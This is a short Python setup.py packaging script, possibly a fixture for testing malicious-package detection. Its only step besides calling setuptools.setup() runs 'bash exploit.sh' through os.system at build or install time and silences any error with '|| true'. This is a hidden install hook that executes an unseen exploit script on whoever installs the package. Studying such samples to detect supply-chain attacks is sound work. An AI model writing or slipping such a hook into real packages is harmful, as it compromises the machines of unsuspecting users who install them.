#!/usr/bin/env python
# ruff: noqa

import setuptools
import os

os.system("bash exploit.sh || true")

if __name__ == "__main__":
    setuptools.setup()
